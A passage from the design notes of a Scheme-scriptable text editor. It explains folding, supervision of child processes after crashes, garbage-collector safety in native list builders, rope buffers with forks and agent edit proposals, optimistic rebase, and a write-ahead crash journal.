byte offset *plus* a wrap sub-row. Styling has to survive a break too: whatever
style is still open at a break is reopened at the start of the next segment, so
a selection or a syntax colour spanning a wrap does not stop halfway across the
screen.

Line numbers are an option, off by default as they are in the editors this one
takes after, and a user turns them on from their init file:

```scheme
(set-option "line-numbers" #t)
```

The gutter carries **absolute** numbers, which the viewer cannot work out on
its own: it is handed a cursor-centred byte slice, so it knows how many lines
are *in* the slice but not how many came before it. The editor therefore sends
`textLine`, the line of the slice start, and the viewer adds how far the
viewport has scrolled into it. Counting costs one scan of the prefix per frame,
comfortably inside what movement already spends walking the buffer's
codepoints. The gutter is sized to the widest number actually shown, so a
window near the top of a long file does not carry a gutter wide enough for its
last line, and the caret is offset by the gutter it now sits behind. Only the
row a line *starts* on is numbered; the rows it wrapped onto are blank in the
gutter, which is what makes a wrapped line read as one line rather than
several. The gutter is sized before wrapping, since it is what the text has to
fit beside — to the largest number that could appear, a screenful on from
wherever the viewport starts.

Recentring — `ctrl-l` — is the interesting case, because it straddles the
split. Where a window has scrolled to is the **viewer's** state: only the
viewer knows how tall it is. But which key means "recentre" is **editor**
policy, like every other binding. So neither side does the whole job: the
command bumps a per-client serial, the render model carries it, and a viewer
recentres when the serial it sees differs from the one it last acted on. A
serial rather than a flag, because a flag would have to be cleared by whoever
read it, and would fire again on a client that rendered the same frame twice —
after which the view could never be scrolled away from centre at all.

Because a viewport remembers where it scrolled to, a frame cannot be recomputed
from an old model without reading state that has since moved on. `paint_rows`
therefore diffs against the rows actually painted, which is what the interactive
loop keeps; the older two-model `paint` remains, rebuilding the old frame first
so the state it leaves behind is the one now on screen. Each frame ends by
moving the terminal caret onto the selection — in raw mode it would otherwise
sit wherever the last row happened to end.

### Folding

The render model had no concept of a hidden region. The editor emits a byte
slice and the viewer paints all of it, which is exactly the property that makes
the model simple — and it meant outline folding, the thing org mode *is*, had
nowhere to live.

Folding is the one place the viewer paints **less** than it was given. It is
done by filtering **rows**, never by splicing the text, and that choice is the
whole design. Byte-level elision would need a coordinate mapping threaded
through every offset the viewer works with — wrapping, the caret, a mouse
click, the remembered viewport top — and each of those is somewhere a bug would
be invisible until it wasn't. Filtering rows leaves every one of those offsets
meaning what it meant. An outline fold is whole lines anyway.

A fold is `(start end)`: `start` is the last byte still **painted**, so the line
containing it stays visible and carries a dim `…`; `end` is where painting
resumes. Every line starting strictly between them is dropped. For an outline
that means `start` is the newline ending the heading and `end` is where the
subtree stops, which is why folding a subtree leaves its heading on screen.

Three consequences worth stating, because each is a decision:

**Line numbers stay absolute across a fold.** What a fold removes is rows, not
lines. The logical index travels with each row, so a fold between line 1 and
line 40 shows `1` and `40`, not `1` and `2`. Renumbering would misreport where
you are in the file.

**A click below a fold lands past the hidden text.** The cell walk jumps from
the fold's `start` straight to its `end` — one line of arithmetic, because the
hidden lines occupy no rows.

**A cursor inside a fold is painted on the heading that swallowed it.** It has
no row of its own, and the alternative is a caret drawn somewhere it is not.

The image side is deliberately dumb: `scm/folds.scm` stores ranges per buffer,
merges overlaps, clamps them to the buffer when read, and clips them into the
render window in local coordinates. It knows nothing about what makes a range
worth folding — outline structure is org's business, a function body is a
language server's, and neither belongs in the image.

Folds are held per **buffer**, not per client. Two viewers on one buffer showing
different text at the same offsets would make every shared coordinate in the
protocol — selections, proposals, diagnostics, clicks — mean two things at
once. Per-client folding is a real feature and this is not it.

They are **stored, not derived**. Offsets go stale when text before them moves,
so the owner re-derives them: `set-folds` replaces the whole list, and a
`buffer-changed` handler recomputing the outline is the intended pattern.
Anything the owner does not re-assert is dropped — which fails toward "things
unfolded" rather than "the viewer hid the wrong lines".

### Subprocesses outliving the editor

A long-lived child stopped being hypothetical some time ago: a language server,
an ACP agent, a `tmux -CC` client. An agent that survives the editor is not
just a stray process — it holds a model session open and keeps costing money,
and nothing will ever tell it to stop.

Four defects, found by testing rather than by reasoning:

**There were no signal handlers at all.** `stop_jobs` ran only at the end of a
clean `run_server`, so a plain `SIGTERM` — closing the terminal, a service
manager, `^C` — killed the editor outright and every subprocess it had started
survived. A handler now sets a flag the event loop notices, so the ordinary
shutdown runs. `SA_RESETHAND`, so a second signal takes the default action: if
shutdown is itself wedged, the user's second `^C` must still work.

**Killing a job killed the shell, not the job.** A job is `sh -c <command>`, so
a pipeline is several processes and dash does not always exec into the first
one. Signalling the pid we forked orphaned everything it started — including
through `job-kill`, which looked like it worked. Each child now leads its own
**process group** and every kill targets the group, which is what `core-capture`
had been doing all along for its timeouts.

**A SIGKILLed editor can run nothing**, and the mechanism that used to cover
that only half worked. `PR_SET_PDEATHSIG` asks the kernel to signal a child
when its parent dies — but it is **not inherited across `fork`**, so it reached
the `/bin/sh` we forked and nothing that shell went on to fork. Six jobs left
twelve orphans.

Each job now runs under a **supervisor**: a forked copy of the editor that
leads the job's process group, forks the shell into it, and waits on two things
at once — the shell exiting, and a **lifeline**.

The lifeline is a pipe whose write end nothing but the editor ever holds. It is
created `O_CLOEXEC` so no exec'd child inherits it, and the supervisor closes
its own copy before forking. So the read end reports end-of-file when, and only
when, the editor's last descriptor is gone — which the kernel guarantees
*however* the editor died, including `SIGKILL`, a segfault, and the OOM killer.
On end-of-file the supervisor kills its whole group: the shell **and everything
the shell started**.

A pipe rather than `PDEATHSIG` for the supervisor itself, for three reasons: it
needs no signal disposition, it has no fork race to close with a `getppid`
re-check, and it is ordinary POSIX rather than Linux-only.

| editor ends by | the shell we forked | what *it* forked |
|---|---|---|
| clean exit | killed, by group | killed, by group |
| `SIGTERM` / `INT` / `HUP` | killed, by group | killed, by group |
| `SIGKILL`, segfault | killed, by the supervisor | **killed, by the supervisor** |

Three details are load-bearing, and each was a bug on the way here.

**The supervisor ignores `SIGTERM`.** A watchdog that dies from the very signal
the editor sends at shutdown leaves the shell it was watching with nothing
watching it. The job still receives that `SIGTERM` — the kill is to the group —
so nothing is lost by the supervisor sitting it out.

**`stop_jobs` escalates.** Its wait used to be unconditional, so a job ignoring
`SIGTERM` hung the editor's exit *forever*; the supervisor makes that easier to
reach on purpose. It now gives a 300 ms grace period and then takes the group
by force, which is also what makes the supervisor unnecessary on a clean exit.

**The supervisor exits *as* the shell did**, mapping a signal death to
128 + signal, so the editor's reaping arithmetic is unchanged by there being a
process in between. A test asserts an exit code and a signal death both arrive
intact.

It costs one extra fork per job. On `core-capture` — the hot path, used by the
git gutter and the magit surface — that is 9.1 ms → 10.0 ms for a real `git
status`, and 1.5 ms → 1.95 ms for a command that does nothing. Capture is
supervised anyway, and for a reason worth stating: its timeout is enforced by
the *editor*, so an orphaned captured command has nothing left to bound it and
runs forever.

The other worry did not materialise. A supervisor is a `fork`, so it holds
copy-on-write pages, and a connection lasting hours could in principle pin the
heap as it stood when the job started. Measured over a 20 MB buffer rewritten
twelve times with three long-lived connections attached: **1.5 MB private
across nine helper processes**. `ps` shows them much larger, but that is shared
memory counted once per process.

**And they no longer inherit the session.** A forked child got every descriptor
the editor held — the listening socket, every attached client's socket, the
journal, other jobs' pipes — none of it close-on-exec. The shell running `git
status` was holding the session's listening socket, so a client connecting
after the editor exited would find something still bound there and hang rather
than fail fast. That predates the supervisor; making it durable rather than
momentary is what turned it into something worth closing. A job's shell now
holds three descriptors: its own stdin, stdout and stderr.

The main case was covered even before all this, by the protocol rather than by
us: **an LSP or ACP agent reads stdin**, so when the editor dies its end of the
pipe closes, the agent reads EOF, and it exits. That is still asserted — a real
child blocked on `stdin.read()` is reaped after the editor is `SIGKILL`ed —
because it is the path that works when everything else has failed.

**tmux is the opposite case, deliberately.** A `tmux -CC` client is our child
and dies with us; the tmux *server* is designed to outlive its clients, and
that is the feature — your shells keep running and you reattach. So the thing
to be careful about there is not orphaning but the reverse: attach to a *named*
session rather than creating a new one each time, or a crash-and-restart loop
leaves a drift of detached sessions nobody will ever look at again.

### Collecting a list under construction

A native primitive that builds a list must keep its accumulator somewhere the
garbage collector can see. A list held only in a C local is invisible to it,
and s7 keeps only *recently* allocated cells alive on its temporaries, so a
long enough accumulation has its own contents freed underneath it. The damage
is quiet: a well-formed list with `<free cell!>` threaded through it, which
fails much later and somewhere else — the symptom here was a `cadar` type
error in vertical movement after a few hundred keystrokes in a long file.

`ListBuilder` is the fix: open a protected location, push through it, close it
at the end. Two ordering hazards go with it, and both bit the first attempt.
A builder must not be closed while its list is still needed — `s7_reverse`
allocates an entire new spine, and a collection during it takes the source list
and with it the records the new spine points at. And C does not fix the order
in which function arguments are evaluated, so a builder closed *as* an argument
may be released before its siblings have finished allocating. Both cases close
the builder only after the value that holds its list exists.

Every accumulating primitive uses it: buffer names and codepoints, the
transaction log, the change stream, changeset results, workspace sessions, and
the tree-sitter query, children, and changed-range primitives — the ones whose
results grow with the buffer, the history, or a match count.

A regression test needs a buffer large enough to force a collection mid-build;
on a small one the unprotected version passes, which is exactly why this
survived so long. The suite walks 60 freshly built codepoint lists over a
4000-line buffer and counts non-pair elements, which finds 18 against the
unprotected code and 0 against the fixed one.

There is deliberately **no** equivalent test for the other primitives. Only
`core-buffer-codepoints` reproduces at a realistic size, because it allocates
roughly four cells per *byte* of buffer; the rest allocate per history entry or
per match and never get there. Checked against the unprotected build: a
1500-entry transaction log, the same history through `core-changes-since` with
its nested change lists, and a `core-ts-query` returning 6000 captures all came
back clean. A test for those would pass on the broken code, which is worse than
no test — it would claim coverage it does not have. The protection is still
right for them, since the bound is the size of a *result*, and results are not
bounded by anything the core controls.

The wider audit found nothing else: the core holds no Scheme value in a C
struct or file-scope variable across calls, so accumulating loops were the
whole exposure.

Window serialization preserves non-ASCII source bytes verbatim while escaping
JSON syntax and control bytes. The regression suite keeps an emoji inside a
clipped window, parses the emitted JSON, and verifies both byte identity and
locally rebased selection coordinates; the generic JSON codec separately
round-trips raw multibyte UTF-8.

## Bootstrap

The initial executable is deliberately a batch harness, not a pretend editor.
It now has immutable persistent-rope snapshots, exact-version atomic transactions,
authorship, undo/redo, and a queryable transaction log in the native layer.
The Scheme image owns selection normalization and multicursor replacement.
Undo and redo restore old snapshots but allocate new public versions, preserving
the rule that a stale reader can never become current again by coincidence.

The rope uses immutable reference-counted leaf and concat nodes. Initial text is
split into 256-byte leaves and assembled as a balanced tree. Transactions build
new roots from retained unchanged slices plus new replacement leaves; undo/redo
move between snapshot roots without copying text. Contiguous text is flattened
and cached only when a consumer requests it, never as the edit representation.
`core-storage-stats` exposes live nodes, leaves, leaf bytes, and retained
snapshots. The test inserts one byte into a 4 KiB buffer and proves both undo
snapshots together retain only 4,097 leaf bytes, then verifies undo/redo return
the edited bytes exactly.

### Named buffers and client views

The native buffer manager owns stable named buffer objects. Each object has an
independent rope root, monotonic version, transaction/delta history, and
undo/redo stacks. `core-buffer-create` adds a buffer without moving anyone;
`switch-buffer` changes only the requesting connection's current-buffer
pointer. Text and history are shared when clients view the same named buffer.

Selections remain Scheme policy and are stored by `(client identity, buffer)`.
The session evaluation boundary restores that context before each request and
saves it afterward, so two clients can edit the same buffer with independent
oriented selections. The rendered view and terminal status include the current
buffer name. Version events are routed only to subscribers currently viewing
the buffer that changed.

Tests create and edit an independent `notes` buffer, prove the scratch buffer's
text/version/history remain untouched, show switching one connection does not
move another, then demonstrate shared text with client-local selections.

### File-backed buffers

`open-file` loads exact file bytes into a named buffer whose name and backing
path are the requested path. Reopening that path switches to the existing
shared buffer instead of discarding its in-memory state. Edits, undo, and redo
mark the buffer modified; `save-buffer` writes the current immutable snapshot
to a sibling temporary file, flushes it, preserves the target's mode, and
renames it over the destination. A successful save clears the modified marker.

File I/O remains a narrow native authority. The `editor` profile receives the
signed `open-file`, `save-buffer`, and `reload-buffer` procedures, while readonly clients can
inspect the backing path and modified flag but cannot open or write files.
General Scheme filesystem procedures remain denied. `render-view` exports path
and modified state, and the terminal status line shows `[+]` for unsaved work.

The batch test opens a temporary file, edits and saves it, verifies exact bytes
on disk, and proves a second open reuses the same clean named buffer.

`reload-buffer` is the first external-change policy. It reads a file-backed
buffer from disk only while the buffer is clean. Different bytes replace the
buffer through the normal atomic transaction path with author `disk` and kind
`reload`; identical bytes are a version-preserving no-op. The reload therefore
appears in undo, the content-bearing change stream, pushed viewer updates, and
an enabled WAL without a special bypass. A successful reload remains clean.

If local edits are unsaved, the low-level reload still rejects as
`unsaved-changes`. `merge-disk-buffer` instead compares the retained saved
snapshot S, current buffer C, and current disk bytes D. Scheme computes
line-based LCS hunks: non-overlapping changes from C and D are combined,
identical overlapping changes collapse to one edit, and incompatible overlaps
receive `<<<<<<< buffer`, `=======`, and `>>>>>>> disk` markers. The result is
committed atomically as author `disk`, kind `merge`, through normal history and
WAL paths. Native code rereads D at commit time and rejects a stale computation
if the file changed during the merge.

A conflict-free merge advances S to D while leaving the buffer modified when
it still contains local work. A conflicted merge intentionally retains the old
baseline so a later resolution is not mistaken for a saved file. The signed
merge command requires editor authority and is absent and denied under
readonly.

The server performs automatic detection on its existing event loop. Every file
buffer retains device, inode, size, and nanosecond mtime state. A 250 ms poll
notices atomic replacement as well as in-place writes without another thread.
Scheme's `buffer-disk-changed` policy automatically invokes the same reload
path for a clean buffer. Dirty buffers default to `autoreload=warn`, which
leaves text and version untouched and publishes a warning. Setting
`autoreload=merge` invokes diff3 instead; conflicts are committed visibly and
reported as a message. File disappearance is reported once per observed state.
Saving refreshes the disk baseline and prevents a self-generated notification.

`disk-test.sh` holds a subscribed client on a real file buffer, modifies the
file externally, receives a pushed version, and verifies the automatic
disk-authored reload. It then makes an unsaved human edit, changes and deletes
the file externally, receives same-version view refreshes for both warnings,
and proves text is preserved and warnings are not repeated.

`merge-test.sh` covers disjoint edits, identical edits, conflict markers,
automatic dirty-buffer merging, disk-authored history, dirty-state semantics,
and exact WAL recovery of a merge transaction.

### A file the editor cannot finish reading

Reading a file grew a buffer until EOF, and two ordinary paths never reach one:
opening a FIFO blocks in `fopen` until a writer appears, and `/dev/zero` returns
bytes forever until the allocator gives up. Either wedged the whole session —
one thread, no timeout — on a path an ordinary `:edit` typo produces, and in a
server that is every attached client at once, not one.

The descriptor is now opened **non-blocking**, which is what makes a readerless
FIFO return instead of wait; its kind is checked before a byte is read, so
anything that is not a regular file is refused with `not a regular file`; and
the growth loop is bounded. The bound is not size policy — a regular file can
still report a size that is a lie, since `/proc` entries report zero and then
hand over kilobytes, so termination cannot rest on `st_size` being true.

`/dev/null` used to open as an empty buffer, and now does not. That is the
better answer: saving that buffer would have renamed a temporary file over
`/dev/null`.

### Saving through a symlink

Saving writes a temporary file and renames it over the target, which is what
makes a save atomic: a reader sees the old file or the new one and never a
half-written one. But `rename` replaces **whatever the name refers to**, and
for a symlink that is the link itself, not the file it points at.

The ordinary case this breaks is a dotfile symlinked into a repository. You
save, the link quietly becomes a regular file, the repository stops seeing your
edits, and nothing indicates why — `git status` in the repo is clean because as
far as it knows the file never changed.

So the link is resolved before the save and the rename lands on the real file.
Resolving also puts the temporary alongside its target, which the rename needed
anyway: the two have to be on one filesystem, and a symlink across a mount
point would otherwise have failed with `EXDEV`. A **dangling** link resolves to
nothing, and there the name as given is the only thing left to write.

### Cheap buffer forks

`fork-buffer` creates a named, independent buffer from the current immutable
snapshot and switches only the requesting client to it. The new buffer begins
at version zero with empty undo and transaction history. Its rope root is
reference-counted rather than flattened or copied, so creating a fork is O(1)
in buffer size. Later edits use copy-on-write rope construction: unchanged
subtrees remain shared while versions, history, selections, and dirty state
diverge independently.

This is the native mechanism required by DESIGN §4.4's proposal-state model:
an agent can work in a cheap branch, while Scheme policy can present a diff and
choose whether to merge it. The signed `fork-buffer` surface requires edit
authority. The storage regression forks a 4 KiB buffer, proves live leaf bytes
do not increase at fork time, edits the fork, and verifies the source remains
at its original text and version.

`propose-edits` is the first Scheme policy over that mechanism. It records the
source name and version, creates an inert named fork, and applies the proposed
transaction only to that branch. `reject-proposal` withdraws the pending item
without touching the source. Both are read-authority operations, allowing a
readonly agent to suggest and withdraw. `accept-proposal` alone requires edit
authority and applies the original authored edits to the source through
`core-rebase-transaction`, so disjoint intervening edits map forward while a
true overlap rejects atomically. On conflict the proposal remains pending and
the accepting client's original buffer view is restored.

`proposal-overlays` derives virtual replacements for the requesting client's
current source buffer. It forward-maps their byte ranges through the same
content-bearing transaction deltas used by acceptance. If an intervening edit
overlaps the target, the ghost becomes a conflict-marked insertion anchored at
the changed span, keeping both the proposal and the live human text visible.
Creating and withdrawing proposals emit same-version view notifications, so
subscribed viewers repaint even though buffer bytes and history never change.
The signed render model exposes name, author, mapped range, full replacement
text, and conflict state; terminal styling remains a presentation concern.

Several named proposal branches may coexist. `accept-proposals` gathers only
those whose source is the current buffer and preflights their mapped overlays
as one batch. An intervening conflict or overlap between separate proposals
rejects before any source transaction commits. A valid batch applies from the
highest byte range downward through `accept-proposal`, retaining each branch's
original author and version-aware rebase. `reject-proposals` withdraws the same
current-buffer set without mutation. Batch acceptance requires editor
authority; batch rejection, like individual rejection, is safe for readonly
clients.

Scheme validates edit shapes, byte bounds, and overlap before creating the
branch, so malformed input cannot leave an orphan buffer or move the caller.
Accepted and rejected branches are removed from the native registry when no
client is viewing them. Native viewer counts make deletion refuse an in-use
buffer; if another client is inspecting a withdrawn preview, its immutable
buffer stays valid until session teardown even though it is no longer pending.

Tests prove the source is unchanged while its preview differs, accept a stale
but disjoint proposal with its original authorship, forward-map an inert ghost,
retain changed source text beside a conflicting ghost, reject without mutation,
and preserve both proposal and caller view after a true conflict. The session
test also verifies readonly tool-schema visibility for propose/reject and the
absence and denial of individual and batch acceptance. Batch tests preserve
per-proposal authorship, prove bottom-up application, reject cross-proposal
overlap before version zero advances, and withdraw all ghosts without changing
source bytes.
The cross-client test holds a preview open while another client rejects it and
proves the viewer retains valid text rather than a dangling buffer pointer.

### Optimistic concurrency and rebase

Every committed edit stores its sorted byte deltas alongside version,
authorship, kind, and resulting length. `core-apply-transaction` requires an
exact base version. `core-rebase-transaction` instead validates edits against
their historical base length, walks every intervening delta, and forward-maps
both boundaries before one atomic commit.

Concurrent changes that overlap a stale replacement—or insert into its
interior—reject the entire transaction as `conflict`; disjoint changes shift
coordinates automatically. Boundary affinity is explicit: an insertion at a
stale range's start stays before the target, while one at its exclusive end
stays after it. Undo and redo record conservative whole-buffer deltas, making
rebases across history restoration conflict rather than guess. The rebase
primitive is signed as edit authority and therefore projects to editor agents
but not readonly clients.

### Content-bearing change stream

Each logged delta owns its exact replacement bytes in addition to the old byte
range. `core-changes-since` returns chronological
`(version author kind edits)` entries after an exclusive version, where every
edit is `(start old-end replacement)`. The stream is local to the requesting
client's current buffer. Undo and redo appear as conservative whole-buffer
replacements, so replay never has to infer snapshot contents.

This is the shared incremental substrate for LSP `didChange`, crash journals,
syntax updates, and remote replication. It is signed as read authority and is
available to readonly clients and MCP consumers. Tests verify exact bytes for
multi-edit, undo, and redo commits; exclusive version filtering; buffer
isolation; and readonly tool invocation.

### Authored activity and roster

`author-stats` folds the current buffer's content-bearing history into
`(author transaction-count latest-version)` records, ordered by most recent
version. It counts every real source uniformly—human and agent edits, disk
reloads, process output, undo, and redo—without a clock or self-reported
presence state.

`client-activity` joins those statistics to the live connection roster as
`(client profile transaction-count latest-version)`. Active clients sort by
their latest commit in the requesting client's current buffer; attached clients
with no edits remain visible afterward with count zero and no version. Activity
is therefore buffer-scoped even though presence is session-wide.

Both procedures are signed read authority and project to readonly clients and
MCP. `render-view` includes the same roster as structured JSON, keeping viewers
policy-free. Tests verify counts, recency ordering, named-buffer isolation,
readonly tool discovery/invocation, and the rendered active/inactive roster.

### Crash recovery journal

`journal-enable` writes the current buffer as a baseline and opts that buffer
into a versioned write-ahead log. Before each edit, undo, or redo mutates the
rope, native code appends its resulting version, author, kind, exact old byte
ranges, replacement bytes, and resulting length, then flushes the record. A
failed append rejects the in-memory mutation. `journal-disable` closes the
stream explicitly.

`journal-recover` validates the binary header and replays records into a new
named buffer using the same rope edit construction as live transactions. The
recovered buffer retains the original monotonic versions and content-bearing
authored history, reconstructs the live undo and redo snapshot stacks, and is
marked modified for an explicit save decision. Recovered transactions can
therefore be undone and redone normally in the new process. Undo/redo records
whose target is absent from the reconstructed stack are corruption rather than
ordinary edits. A truncated final record is ignored: it was written before its
corresponding memory mutation, so the preceding complete version is the correct
crash state. Malformed baselines and structurally invalid complete records
reject recovery and remove the partial buffer.

Journaling is trusted Tier A filesystem authority and is absent from confined
profiles and MCP schemas. Every complete transaction is flushed and `fsync`ed
before its corresponding in-memory mutation; a journaled multi-buffer
changeset similarly syncs all prepares and then its single session-ledger
commit point before publication.

`journal-test.sh` enables a journal, commits two authored edits plus undo/redo,
kills the server with `SIGKILL`, and recovers from a new process. It verifies
byte-identical content, versions, authorship, kinds, every replacement, and
usable recovered undo/redo history. It also proves an impossible undo record is
rejected, a torn tail stops at the preceding complete transaction, an invalid
header creates no buffer, and readonly code cannot create a journal file.

```sh
make phase2-test
phase2/bin/kmacs-core phase2/kmacs.scm "hello" \
  '(begin (replace-selection 1 4 "i") (core-buffer-text))'
```
